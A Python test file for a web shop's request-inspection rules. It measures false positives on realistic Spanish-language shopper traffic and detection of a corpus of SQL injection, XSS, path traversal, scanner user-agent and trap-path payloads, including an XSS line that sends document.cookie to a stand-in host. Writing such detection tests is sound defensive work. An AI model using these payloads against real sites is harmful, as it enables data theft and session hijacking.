"""Falsos positivos y detección de las reglas del Vigía con tráfico realista.

- Corpus NORMAL: lo que manda un cliente argentino (o un juez probando la tienda).
  No puede tener NINGÚN hallazgo "grave" (los que desvían a la tienda trampa).
- Corpus de ATAQUES: payloads reales de sqlmap, nikto, nuclei, XSS, traversal y trampas.
  La detección tiene que ser alta.

Las peticiones se arman igual que registro.py: query y formularios url-encoded.
También se comprueba que vigia/reglas.py (la copia) da lo mismo que tienda/reglas_vigia.py.
"""

import importlib.util
import json
from pathlib import Path
from urllib.parse import urlencode

from tienda.registro import _es_trampa
from tienda.reglas_vigia import analizar_peticion

# Hallazgos que hacen que el portero desvíe a la tienda trampa.
GRAVES = {"trampa", "sqli", "xss", "traversal", "scanner"}

CHROME = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
FIREFOX = "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"
SAFARI_IOS = "Mozilla/5.0 (iPhone; CPU iPhone OS 17_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Mobile/15E148 Safari/604.1"
ANDROID = "Mozilla/5.0 (Linux; Android 14; SM-A546E Build/UP1A.231005.007) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.6778.104 Mobile Safari/537.36"
EDGE = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.2903.70"
MAC_SAFARI = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15"
SAMSUNG = "Mozilla/5.0 (Linux; Android 13; SAMSUNG SM-S911B) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/26.0 Chrome/122.0.0.0 Mobile Safari/537.36"
CURL = "curl/8.5.0"
WGET = "Wget/1.21.4"
REQUESTS = "python-requests/2.32.3"
HTTPIE = "HTTPie/3.2.4"
NAVEGADORES = [CHROME, FIREFOX, SAFARI_IOS, ANDROID, EDGE, MAC_SAFARI, SAMSUNG, CURL, WGET, REQUESTS, HTTPIE]

COOKIE = "session=.eJwlzjEOwjAMBdC7ZHaH2E6cpJdBTuwvWNt0Qtwdie6t3D8.Z1x9Qg.kq3J-4bU0Fi9aW_bP7xPQ_8xYk; _ga=GA1.1.1234567890.1733990000"


def peticion(metodo="GET", ruta="/", query=None, form=None, cuerpo=None, ua=CHROME, headers=None):
    """Devuelve los tipos que marcan las reglas (más 'trampa' si la ruta es trampa)."""
    if isinstance(query, (list, dict)):
        query = urlencode(query)
    if form is not None:
        cuerpo = urlencode(form).encode()
    elif isinstance(cuerpo, str):
        cuerpo = cuerpo.encode()
    cabeceras = {"user-agent": ua, **(headers or {})}
    tipos = {h["tipo"] for h in analizar_peticion(metodo, ruta, query or "", cabeceras, cuerpo or b"")}
    if _es_trampa(ruta):
        tipos.add("trampa")
    return tipos


def _buscar(texto, **extra):
    return dict(ruta="/", query={"q": texto, **extra})


def _resena(texto, producto=3):
    return dict(metodo="POST", ruta=f"/resenas/{producto}", form={"csrf": "Ij3kL9xYz.abc", "texto": texto})


def _perfil(nombre, direccion):
    return dict(metodo="POST", ruta="/perfil/", form={"csrf": "Ij3kL9xYz.abc", "nombre": nombre, "direccion": direccion})


BUSQUEDAS = [
    "mate", "Mate de calabaza", "yerba 1/2 kg", "yerba 1kg", "dulce de leche", "D'Angelo", "café & té",
    "100% algodón", "<3", "mate <3", "🧉", "alfajores 🍫🍫", "termo 1 L", "select", "drop", "union", "or", "and",
    "script", "Select premium", "taza 350ml", "miel pura", "bombilla alpaca", "O'Higgins", "galletitas (avena)",
    "\"yerba suave\"", "precio < 5000", "mates > 3", "rock & roll", "Dog & Cat", "Mc'Donald", "it's", "café; té",
    "yerba - sin palo", "termo #1", "50% off", "2x1", "a+b", "mate & bombilla & termo", "regalo día del padre",
    "javascript", "drop shipping", "union de rugby", "select & drop", "cafe or te", "yerba and mate",
    "¿tienen envío?", "ñandú", "pingüino", "Ñoquis", "té / café", "1/4 kg", "c/ palo", "s/ TACC",
    "dulce de leche 'La Serenísima'", "D'Angelo -- oferta", "alfajor x6 (negro)",
]

RESENAS = [
    "Muy bueno!!! Lo recomiendo 100%. Llegó en 2 días :)",
    "La yerba es \"suave\" como dice; ideal para el mate de la mañana (y la tarde).",
    "Pedí 1/2 kg y vino 1 kg... genial!!! <3 <3",
    "Comparé con la de https://www.mercadolibre.com.ar/yerba?x=1&y=2 y esta es mejor.",
    "El termo mantiene 24 hs; probé con agua a 80°C. 10/10 👌🧉",
    "Mi abuela dice: 'el mejor dulce de leche que probé'. Y eso que es exigente.",
    "Dejé otra reseña; update del pedido: llegó todo perfecto",
    "No me gustó; delete esta reseña si quieren, pero la bombilla se tapa.",
    "Precio/calidad excelente. Si comparan (ver ../ arriba) van a ver que conviene.",
    "Llegó rápido.../ muy contento",
    "Best 'mate' and 100% recommended!",
    "Calidad 'premium' -- vale la pena",
    "Es 'lo más' or 5 estrellas jaja",
    "Probé con <b>leche</b> y queda bárbaro (sin html, obvio)",
    "La descripción dice 'sin TACC' #celiaquía, confirmo que no me hizo mal.",
    "Lo uso para la oficina, cargo el script de la mañana: mate, facturas y a laburar.",
    "Pregunta: ¿el alfajor tiene 'dulce de leche' o mousse? Respondan porfa!!",
    "Tuve un problema con el pedido #1234 pero el soporte (Juan) lo resolvió en 10'.",
    "Union de colores hermosa; select el negro y no me arrepiento.",
    "Le doy 4/5 - el envío tardó (pero avisaron). Producto: 5/5.",
    "Mi hijo escribió esto: \"ta' re bueno\" 😂😂",
    "Comprado el 12/12/2026 a las 10:30; precio $ 4.500,00 (con cupón BIENVENIDA10).",
    "1) llegó bien\n2) buen precio\n3) lo volvería a comprar\n\nSaludos desde Córdoba!",
    "Es online = re fácil la compra, <3 la tienda",
    "Fui a la web del fabricante (https://fabricante.com.ar/productos?id=5&cat=mates) y es el mismo.",
    "Leí en un foro: 'select * de las mejores yerbas' y esta estaba primera lol",
    "Wow!!! & gracias por el regalo :-) ;-) :-(",
    "Comentario con barra invertida C:\\Users\\yo\\fotos no sé por qué lo pegué",
    "La caja decía 'Hecho en Argentina' -- y se nota la calidad.",
    "D'Angelo me lo recomendó y tenía razón. Gracias D'Angelo!",
]

PERFILES = [
    ("Juan O'Higgins", "O'Higgins 1234"),
    ("María José Pérez-Gómez", "Av. Corrientes 1234 Piso 3 #B"),
    ("Ana D'Angelo", "Pje. 9 de Julio - Dpto 4/5"),
    ("Lucía (Lu) Fernández", "Calle 50 N° 1234 e/ 7 y 8, La Plata"),
    ("José Ñúñez", "Ruta 8 km 52.5 - Lote 'B' #3"),
    ("Pedro & Hijos SRL", "Av. Santa Fe 3200; 2° \"A\""),
    ("Agustina 🧉", "Bv. Oroño 1500, Rosario (timbre roto)"),
    ("Tomás", "Av. del Libertador 5000 - Torre 2 - 10°C"),
    ("O'Connor", "Calle 1 or 2, cualquiera"),
]

EMAILS = [
    "juan.perez+compras@gmail.com", "maria-jose_99@hotmail.com.ar", "ana.d'angelo@yahoo.com",
    "ventas@mi-empresa.com.ar", "test+juez-1@example.org", "a--b@ejemplo.com",
]

RUTAS_NORMALES = (
    [f"/productos/{i}" for i in range(1, 21)]
    + ["/", "/pedidos/", "/pedidos/1", "/pedidos/1/pagar", "/carrito/", "/perfil/", "/login", "/registro",
       "/admin/", "/admin/productos/3/editar", "/admin/productos/nuevo", "/static/estilos.css", "/favicon.ico",
       "/robots.txt", "/productos/3/", "/static/img/mate.png"]
)


def _corpus_normal():
    casos = []
    for i, texto in enumerate(BUSQUEDAS):
        casos.append((f"búsqueda {texto!r}", {**_buscar(texto), "ua": NAVEGADORES[i % len(NAVEGADORES)]}))
    casos.append(("filtros de precio", dict(ruta="/", query="min=100&max=5000&orden=precio_asc")))
    casos.append(("filtros + búsqueda", dict(ruta="/", query={"q": "yerba 1/2 kg", "min": "1.500,50", "max": "", "orden": "precio_desc"})))
    for i, texto in enumerate(RESENAS):
        casos.append((f"reseña {texto[:40]!r}", {**_resena(texto, i % 10 + 1), "ua": NAVEGADORES[i % len(NAVEGADORES)]}))
    for nombre, direccion in PERFILES:
        casos.append((f"perfil {direccion!r}", _perfil(nombre, direccion)))
    for email in EMAILS:
        form = {"csrf": "Ij3kL9xYz.abc", "email": email, "clave": "Mi'Clave#2026--"}
        casos.append((f"login {email}", dict(metodo="POST", ruta="/login", form=form)))
        casos.append((f"registro {email}", dict(metodo="POST", ruta="/registro", form={**form, "nombre": "Juan O'Brien"})))
    for i, ruta in enumerate(RUTAS_NORMALES):
        for ua in (NAVEGADORES[i % len(NAVEGADORES)], CURL):
            headers = {"cookie": COOKIE, "referer": "https://www.google.com/search?q=mate+%26+yerba+d%27angelo"}
            casos.append((f"GET {ruta} ({ua[:20]})", dict(ruta=ruta, ua=ua, headers=headers)))
    casos += [
        ("login con siguiente", dict(metodo="POST", ruta="/login", query="siguiente=%2Fpedidos%2F1",
                                     form={"csrf": "x", "email": "juan@gmail.com", "clave": "c"})),
        ("agregar al carrito", dict(metodo="POST", ruta="/carrito/agregar", form={"csrf": "x", "producto_id": "3", "cantidad": "2"})),
        ("actualizar carrito", dict(metodo="POST", ruta="/carrito/actualizar/3", form={"csrf": "x", "cantidad": "5"})),
        ("cupón", dict(metodo="POST", ruta="/carrito/cupon", form={"csrf": "x", "codigo": "BIENVENIDA10"})),
        ("checkout", dict(metodo="POST", ruta="/pedidos/checkout", form={"csrf": "x"})),
        ("admin edita producto", dict(metodo="POST", ruta="/admin/productos/3/editar", form={
            "csrf": "x", "nombre": "Mate de calabaza (curado)", "precio": "8.900,00", "stock": "15",
            "descripcion": "Mate curado; tamaño mediano. 100% natural.\nIncluye bombilla <3 -- ¡oferta!"})),
        ("admin producto nuevo", dict(metodo="POST", ruta="/admin/productos/nuevo", form={
            "csrf": "x", "nombre": "Yerba 'La Abuela' 1/2 kg", "precio": "2500", "stock": "40",
            "descripcion": "Yerba con palo & sin TACC. Ver https://laabuela.com.ar/info?lote=5"})),
        ("juez con curl y JSON", dict(metodo="POST", ruta="/carrito/agregar", ua=CURL,
                                      cuerpo=json.dumps({"producto_id": 3, "cantidad": 1}),
                                      headers={"content-type": "application/json"})),
        ("juez con curl -I", dict(metodo="HEAD", ruta="/", ua=CURL)),
        ("query con utm", dict(ruta="/productos/3", query="utm_source=instagram&utm_medium=story&utm_campaign=dia_del_padre&fbclid=IwAR0x")),
    ]
    return casos


CORPUS_NORMAL = _corpus_normal()

ATAQUES = [
    # --- SQLi (sqlmap y manuales)
    ("sqli or 1=1", "sqli", _buscar("' OR 1=1--")),
    ("sqli codificado", "sqli", dict(ruta="/", query="q=%27%20OR%201%3D1--")),
    ("sqli doble codificado", "sqli", dict(ruta="/", query="q=%2527%2520OR%25201%253D1--")),
    ("sqli or 'a'='a", "sqli", _buscar("' or 'a'='a")),
    ("sqli login admin'--", "sqli", dict(metodo="POST", ruta="/login", form={"email": "admin'--", "clave": "x"})),
    ("sqli login admin' #", "sqli", dict(metodo="POST", ruta="/login", form={"email": "admin' #", "clave": "x"})),
    ("sqlmap boolean", "sqli", _buscar("mate' AND 4523=4523 AND 'qFtv'='qFtv")),
    ("sqlmap boolean con paréntesis", "sqli", _buscar("mate') AND 4523=4523 AND ('qFtv'='qFtv")),
    ("sqlmap time", "sqli", _buscar("mate' AND SLEEP(5)-- xYzw")),
    ("sqlmap time pg", "sqli", _buscar("mate';SELECT PG_SLEEP(5)--")),
    ("sqlmap union", "sqli", _buscar("mate' UNION ALL SELECT NULL,NULL,CONCAT(0x71766a7a71,0x4a)-- -")),
    ("sqlmap union sin comilla", "sqli", _buscar("-1 UNION ALL SELECT NULL,NULL,NULL-- -")),
    ("union con comentarios", "sqli", _buscar("1 UNION/**/SELECT password FROM usuarios")),
    ("information_schema", "sqli", _buscar("1 AND 1=0 UNION SELECT table_name FROM information_schema.tables")),
    ("stacked drop", "sqli", _buscar("1; DROP TABLE usuarios")),
    ("benchmark", "sqli", _buscar("1 AND BENCHMARK(5000000,MD5(1))")),
    ("waitfor", "sqli", _buscar("1'; WAITFOR DELAY '0:0:5'--")),
    ("or con comentario inline", "sqli", _buscar("1'/**/OR/**/1=1-- -")),
    ("order by", "sqli", _buscar("mate' ORDER BY 10-- -")),
    ("sqli en cookie", "sqli", dict(ruta="/", headers={"cookie": "carrito=1' OR '1'='1"})),
    # --- XSS
    ("xss script", "xss", _buscar("<script>alert(1)</script>")),
    ("xss script mayúsculas", "xss", _buscar("<ScRiPt>prompt(1)</ScRiPt>")),
    ("xss img onerror", "xss", _buscar("<img src=x onerror=alert(1)>")),
    ("xss svg onload", "xss", _buscar("<svg/onload=confirm(1)>")),
    ("xss svg sin cerrar", "xss", _buscar("<svg/onload=confirm(1)")),
    ("xss rompe atributo", "xss", _buscar("\"><script>alert(document.domain)</script>")),
    ("xss javascript: en siguiente", "xss", dict(ruta="/login", query="siguiente=javascript:alert(1)")),
    ("xss JaVaScRiPt:", "xss", dict(ruta="/login", query="siguiente=JaVaScRiPt%3Aalert(1)")),
    ("xss iframe", "xss", _buscar("<iframe src=//evil.com></iframe>")),
    ("xss body onload", "xss", _resena("<body onload=alert(1)>")),
    ("xss details ontoggle", "xss", _resena("<details open ontoggle=confirm(1)>")),
    ("xss input autofocus", "xss", _resena("<input autofocus onfocus=print()>")),
    ("xss codificado", "xss", dict(ruta="/", query="q=%3Cscript%3Ealert(1)%3C%2Fscript%3E")),
    ("xss doble codificado", "xss", dict(ruta="/", query="q=%253Cscript%253Ealert(1)%253C%252Fscript%253E")),
    ("xss document.cookie", "xss", _resena("<a href=# onclick=fetch('//e.com/'+document.cookie)>ver</a>")),
    ("xss en contexto js", "xss", _buscar("';alert(1);//")),
    ("xss plantilla", "xss", _buscar("{{constructor.constructor('alert(1)')()}}")),
    ("xss en perfil", "xss", _perfil("<img src=x onerror=alert(1)>", "Calle 1")),
    # --- Path traversal
    ("traversal simple", "traversal", dict(ruta="/archivo", query="f=../../etc/passwd")),
    ("traversal un nivel", "traversal", dict(ruta="/archivo", query="f=../config.py")),
    ("traversal en la ruta", "traversal", dict(ruta="/static/../../tienda/__init__.py")),
    ("traversal codificado", "traversal", dict(ruta="/archivo", query="f=%2e%2e%2f%2e%2e%2fetc%2fpasswd")),
    ("traversal doble codificado", "traversal", dict(ruta="/archivo", query="f=%252e%252e%252f%252e%252e%252fetc%252fpasswd")),
    ("traversal ....//", "traversal", dict(ruta="/archivo", query="f=....//....//etc/passwd")),
    ("traversal windows", "traversal", dict(ruta="/archivo", query="f=..\\..\\windows\\win.ini")),
    ("traversal file://", "traversal", dict(ruta="/archivo", query="url=file:///etc/passwd")),
    ("traversal en siguiente", "traversal", dict(ruta="/login", query="siguiente=../../admin")),
    ("traversal /etc/shadow", "traversal", dict(ruta="/archivo", query="f=/etc/shadow")),
    # --- Scanners (User-Agent)
    ("sqlmap", "scanner", dict(ruta="/", ua="sqlmap/1.8.11#stable (https://sqlmap.org)")),
    ("nikto", "scanner", dict(ruta="/", ua="Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000562)")),
    ("nuclei", "scanner", dict(ruta="/", ua="Nuclei - Open-source project (github.com/projectdiscovery/nuclei)")),
    ("gobuster", "scanner", dict(ruta="/x", ua="gobuster/3.6")),
    ("ffuf", "scanner", dict(ruta="/x", ua="Fuzz Faster U Fool v2.1.0-dev")),
    ("wfuzz", "scanner", dict(ruta="/x", ua="Wfuzz/3.1.0")),
    ("nmap", "scanner", dict(ruta="/", ua="Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)")),
    ("masscan", "scanner", dict(ruta="/", ua="masscan/1.3 (https://github.com/robertdavidgraham/masscan)")),
    ("dirbuster", "scanner", dict(ruta="/x", ua="DirBuster-1.0-RC1 (http://www.owasp.org/index.php/Category:OWASP_DirBuster_Project)")),
    ("hydra", "scanner", dict(metodo="POST", ruta="/login", ua="Mozilla/4.0 (Hydra)")),
    ("zgrab", "scanner", dict(ruta="/", ua="Mozilla/5.0 zgrab/0.x")),
    ("wpscan", "scanner", dict(ruta="/", ua="WPScan v3.8.25 (https://wpscan.com/wordpress-security-scanner)")),
    ("feroxbuster", "scanner", dict(ruta="/x", ua="feroxbuster/2.10.4")),
    ("acunetix", "scanner", dict(ruta="/", ua="Mozilla/5.0 (Windows NT 10.0) acunetix_wvs_security_test")),
    # --- Rutas trampa
    ("trampa .env", "trampa", dict(ruta="/.env")),
    ("trampa .env/", "trampa", dict(ruta="/.env/")),
    ("trampa .git/config", "trampa", dict(ruta="/.git/config")),
    ("trampa backup.sql", "trampa", dict(ruta="/backup.sql")),
    ("trampa wp-login", "trampa", dict(ruta="/wp-login.php")),
    ("trampa admin-viejo", "trampa", dict(ruta="/admin-viejo")),
]

# Ataques que hoy no se detectan a propósito (bajar falsos positivos pesa más).
# Si alguno empieza a detectarse, se puede sacar de acá.
NO_DETECTADOS_ACEPTADOS = set()


def _falsos_positivos(analizar):
    errores = []
    for nombre, kwargs in CORPUS_NORMAL:
        graves = analizar(**kwargs) & GRAVES
        if graves:
            errores.append(f"{nombre}: {sorted(graves)}")
    return errores


def test_trafico_normal_sin_falsos_positivos_graves():
    errores = _falsos_positivos(peticion)
    assert not errores, f"{len(errores)} falsos positivos graves de {len(CORPUS_NORMAL)}:\n" + "\n".join(errores)


def test_corpus_normal_es_grande():
    assert len(CORPUS_NORMAL) >= 150


def test_ataques_deteccion_alta(capsys):
    no_detectados = []
    for nombre, esperado, kwargs in ATAQUES:
        tipos = peticion(**kwargs)
        if not tipos & GRAVES:
            no_detectados.append(nombre)
        elif esperado not in tipos and nombre not in NO_DETECTADOS_ACEPTADOS:
            no_detectados.append(f"{nombre} (marcó {sorted(tipos)}, no {esperado})")
    detectados = len(ATAQUES) - len(no_detectados)
    porcentaje = 100 * detectados / len(ATAQUES)
    with capsys.disabled():
        print(f"\nDetección: {detectados}/{len(ATAQUES)} ataques ({porcentaje:.1f}%)")
    inesperados = [n for n in no_detectados if n not in NO_DETECTADOS_ACEPTADOS]
    assert not inesperados, "Ataques no detectados:\n" + "\n".join(inesperados)
    assert porcentaje >= 90


def _reglas_espejo():
    ruta = Path(__file__).resolve().parent.parent / "vigia" / "reglas.py"
    spec = importlib.util.spec_from_file_location("vigia_reglas_espejo", ruta)
    modulo = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(modulo)
    return modulo


def test_espejo_vigia_da_lo_mismo():
    espejo = _reglas_espejo()
    from tienda import reglas_vigia

    assert espejo.PATRONES and [(t, p, r.pattern) for t, p, r in espejo.PATRONES] == [
        (t, p, r.pattern) for t, p, r in reglas_vigia.PATRONES
    ]
    assert espejo.SCANNERS.pattern == reglas_vigia.SCANNERS.pattern
    assert espejo.RUTAS_SENSIBLES.pattern == reglas_vigia.RUTAS_SENSIBLES.pattern
